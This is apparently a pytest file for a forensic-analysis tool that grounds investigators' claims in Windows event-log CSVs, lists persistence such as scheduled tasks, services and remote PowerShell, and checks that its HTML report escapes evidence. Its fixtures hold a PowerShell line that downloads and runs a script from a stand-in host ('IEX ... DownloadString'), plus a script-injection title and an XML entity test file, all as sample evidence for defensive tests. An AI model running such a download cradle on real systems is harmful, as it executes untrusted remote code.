"""The change list is built by code, and a gold claim has to mean something."""
import csv
import importlib.util
import json
from pathlib import Path

import pytest

from mcp_server.tools import changes, grounding

_SPEC = importlib.util.spec_from_file_location(
    "report", Path(__file__).resolve().parent.parent / "scripts" / "generate_html_report.py")
report = importlib.util.module_from_spec(_SPEC)
_SPEC.loader.exec_module(report)


def _csv(path: Path, rows: list[dict]) -> str:
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=list(rows[0]))
        writer.writeheader()
        writer.writerows(rows)
    return str(path)


# ── proof check ──────────────────────────────────────────────────────────────

SCRIPT = "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.net/a') " + "x" * 3000


@pytest.fixture
def table(tmp_path):
    return _csv(tmp_path / "evtx.csv", [
        {"TimeCreated": "2020-01-02 03:04:05.1", "PayloadData1": "Path: ", "PayloadData2": SCRIPT},
        {"TimeCreated": "2020-01-02 03:05:00.0", "PayloadData1": "Name: ExampleService",
         "PayloadData2": "C:\\Temp\\sample.exe"},
    ])


def _status(table, claim, values, contains=()):
    return grounding._apply_tier2_csv_check(
        {}, [table], values, "d", "id", "EvtxECmd", base_note="",
        contains=list(contains), claim=claim,
    ).status


def test_time_plus_empty_label_proves_nothing(table):
    assert _status(table, "credential tool ran", ["2020-01-02 03:04:05.1", "Path: "]) == "ATTESTED_ONLY"


def test_word_in_long_cell_grounds_a_claim(table):
    assert _status(table, "script from payload.example.net",
                   ["2020-01-02 03:04:05.1"], ["payload.example.net"]) == "GROUNDED"


def test_word_that_is_not_on_the_row_is_contradicted(table):
    assert _status(table, "script", ["2020-01-02 03:04:05.1"], ["mimikatz"]) == "CONTRADICTED"


def test_claim_naming_something_absent_from_the_row_is_not_grounded(table):
    values = ["2020-01-02 03:05:00.0", "Name: ExampleService"]
    assert _status(table, "ExampleService runs sample.exe", values) == "GROUNDED"
    assert _status(table, "ExampleService runs other.exe", values) == "ATTESTED_ONLY"
    assert _status(table, "ExampleService called 192.0.2.10", values) == "ATTESTED_ONLY"


def test_a_process_name_cut_off_by_memory_still_counts(tmp_path):
    table = _csv(tmp_path / "m.csv", [{"PID": "4321", "Owner": "longprocessnam"}])
    values = ["4321", "longprocessnam"]
    assert _status(table, "longprocessname.exe is PID 4321", values) == "GROUNDED"
    assert _status(table, "otherprocessname.exe is PID 4321", values) == "ATTESTED_ONLY"


def test_contains_does_not_match_inside_a_longer_name(tmp_path):
    table = _csv(tmp_path / "t.csv", [{"a": "2020-01-02 03:04:05", "b": "C:\\x\\sample.exe.bak"}])
    assert grounding._verify_exact_value_in_csv([table], ["2020-01-02 03:04:05"], ["sample.exe"])[0] is False


def test_short_contains_word_is_rejected():
    with pytest.raises(grounding.GroundingSchemaError):
        grounding.validate_evidence_quotes(
            {"id": "F", "evidence_quotes": [{"tool": "t", "claim": "c", "contains": "exe"}]})


# ── change list ──────────────────────────────────────────────────────────────

def _ps(command, host, **params):
    # The layout of a real record: comma separated, with Out-Default after it.
    text = f'CommandInvocation({command}): "{command}", ' + "".join(
        f'ParameterBinding({command}): name="{k}"; value="{v}", ' for k, v in params.items()
    ) + ('CommandInvocation(Out-Default): "Out-Default", '
         'ParameterBinding(Out-Default): name="Transcript"; value="True", ')
    return {"EventId": "4103", "Provider": "Microsoft-Windows-PowerShell", "UserName": "d\\someuser",
            "PayloadData1": f"Command Name: {command}", "PayloadData2": f"Host Application = {host}",
            "Payload": json.dumps({"EventData": {"Data": [{"@Name": "Payload", "#text": text}]}})}


_REMOTE = "C:\\Windows\\system32\\wsmprovhost.exe -Embedding"
_ROW = dict.fromkeys(["Payload", "TimeCreated", "EventId", "Provider", "UserName", "PayloadData1",
                      "PayloadData2", "PayloadData3", "ExecutableInfo"], "")


@pytest.fixture
def case(tmp_path, monkeypatch):
    analysis = tmp_path / "analysis"
    (analysis / "evtx").mkdir(parents=True)
    (analysis / "evtx" / "System.evtx").write_bytes(b"x")
    (analysis / "SOFTWARE").write_bytes(b"x")
    task = analysis / "Tasks" / "Nightly Job"
    task.parent.mkdir()
    task.write_text(
        '<?xml version="1.0" encoding="UTF-16"?><Task xmlns="urn:x"><RegistrationInfo>'
        "<Date>2020-01-02T03:00:00</Date><Author>someuser</Author></RegistrationInfo><Actions>"
        "<Exec><Command>cmd.exe</Command><Arguments>/c sample.bat</Arguments></Exec></Actions></Task>",
        encoding="utf-16")
    (analysis / "Tasks" / "bomb").write_text('<!DOCTYPE x [<!ENTITY a "b">]><Task/>', encoding="utf-8")

    def fake_events(evtx_path, event_ids, output_dir, include_all):
        _csv(Path(output_dir) / "evtx.csv", [
            {**_ROW, "TimeCreated": "2020-01-02 03:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-TaskScheduler", "UserName": "someuser", "PayloadData1": "Task: \\Nightly Job"},
            {**_ROW, "TimeCreated": "2020-01-03 00:00:00", "EventId": "7045",
             "Provider": "Service Control Manager", "PayloadData1": "Name: Helper_1a2b3", "ExecutableInfo": "C:\\Temp\\sample.exe"},
            {**_ROW, "TimeCreated": "2020-01-04 00:00:00", "EventId": "7045",
             "Provider": "Service Control Manager", "PayloadData1": "Name: Helper_9f8e7", "ExecutableInfo": "C:\\Temp\\sample.exe"},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:00",
             **_ps("Start-Process", _REMOTE, FilePath="cmd.exe", ArgumentList="/c sample.bat")},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:01", **_ps("Get-ChildItem", _REMOTE)},
            {**_ROW, "TimeCreated": "2020-01-02 06:00:02", **_ps("Remove-Item", "powershell.exe")},
            # Another component using the same number is not a new task.
            {**_ROW, "TimeCreated": "2020-01-02 04:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-Forwarding"},
            # A new task is listed even if it hides under \\Microsoft\\.
            {**_ROW, "TimeCreated": "2020-01-02 05:00:00", "EventId": "106",
             "Provider": "Microsoft-Windows-TaskScheduler",
             "PayloadData1": "Task: \\Microsoft\\Hidden"},
        ])
        return {"error": None}

    def fake_registry(hive_dir, output_dir, include_all):
        _csv(Path(output_dir) / "x" / "registry_TaskCache.csv", [
            {"Path": "\\Microsoft\\Windows\\Builtin", "CreatedOn": "2019-05-01 00:00:00", "Author": ""},
            {"Path": "\\Nightly Job", "CreatedOn": "2020-01-02 03:00:00", "Author": "someuser"},
        ])
        return {"error": None}

    monkeypatch.setattr(changes, "parse_event_logs", fake_events)
    monkeypatch.setattr(changes, "parse_registry", fake_registry)
    return analysis


def test_lists_everything_without_being_told_what_to_look_for(case):
    result = changes.list_persistence(str(case))
    kinds = {(i["kind"], i["name"]) for i in result["items"]}
    assert ("scheduled task created", "\\Nightly Job") in kinds
    assert ("scheduled task created", "\\Microsoft\\Hidden") in kinds
    assert ("scheduled task (registry)", "\\Nightly Job") in kinds
    task_file = next(i for i in result["items"] if i["kind"] == "scheduled task (file)")
    assert task_file["runs"] == "cmd.exe /c sample.bat"
    # The two per-user copies of one service are one row.
    assert [i["count"] for i in result["items"] if i["kind"] == "service installed"] == [2]
    assert not any("Builtin" in i["name"] for i in result["items"])
    assert all(i["name"] for i in result["items"])
    assert any("built-in" in note for note in result["not_checked"])
    assert any("bomb" in note for note in result["not_checked"])


def test_lists_what_was_run_remotely(case):
    result = changes.list_persistence(str(case))
    remote = [i for i in result["items"] if i["kind"] == "remote PowerShell command"]
    assert [(i["name"], i["account"], i["runs"]) for i in remote] == [
        ("Start-Process", "d\\someuser", "FilePath=cmd.exe; ArgumentList=/c sample.bat")]
    assert any("1 remote PowerShell records" in note for note in result["not_checked"])


def test_listed_item_can_be_cited_as_proof(case):
    result = changes.list_persistence(str(case))
    values = ["2020-01-02 03:00:00", "\\Nightly Job"]
    assert grounding._verify_exact_value_in_csv([result["csv_file"]], values)[0]


def test_time_window(case):
    names = {i["name"] for i in changes.list_persistence(str(case), since="2020-01-03")["items"]}
    assert names == {"Helper_1a2b3"}


def test_missing_sources_are_reported(tmp_path):
    (tmp_path / "analysis").mkdir()
    result = changes.list_persistence(str(tmp_path / "analysis"))
    notes = " ".join(result["not_checked"])
    assert "no .evtx" in notes and "no SYSTEM or SOFTWARE" in notes and "task files" in notes


def test_folder_outside_the_case_is_refused(tmp_path, monkeypatch):
    (tmp_path / "case").mkdir()
    monkeypatch.setenv("CASEFILE_CASE_ROOT", str(tmp_path / "case"))
    assert changes.list_persistence(str(tmp_path))["error"]


# ── report ───────────────────────────────────────────────────────────────────

def test_report_escapes_evidence_and_loads_nothing(case):
    root = case.parent
    (root / "findings.json").write_text(json.dumps([{
        "id": "F-1", "title": "<script>alert(1)</script>", "confidence": "INFERRED",
        "observation": "ran tool.exe -k AB12&CD34;EF56GH78 and svchost.exe -k LocalServiceNetwork",
        "interpretation": "i"}]), encoding="utf-8")
    (root / "timeline.json").write_text(json.dumps([
        {"timestamp": "2020-01-02T03:00:00Z", "description": "task made"}]), encoding="utf-8")
    page = report.build(root).read_text(encoding="utf-8")
    assert "<script>" not in page and "&lt;script&gt;" in page
    assert "http://" not in page and "https://" not in page
    assert "[key hidden]" in page and "EF56GH78" not in page
    assert "-k LocalServiceNetwork" in page
    assert "2020-01-02T03:00:00Z" in page
    assert "Nightly Job" in page          # listed by code, though no finding names it
    assert "never read: Prefetch" in page
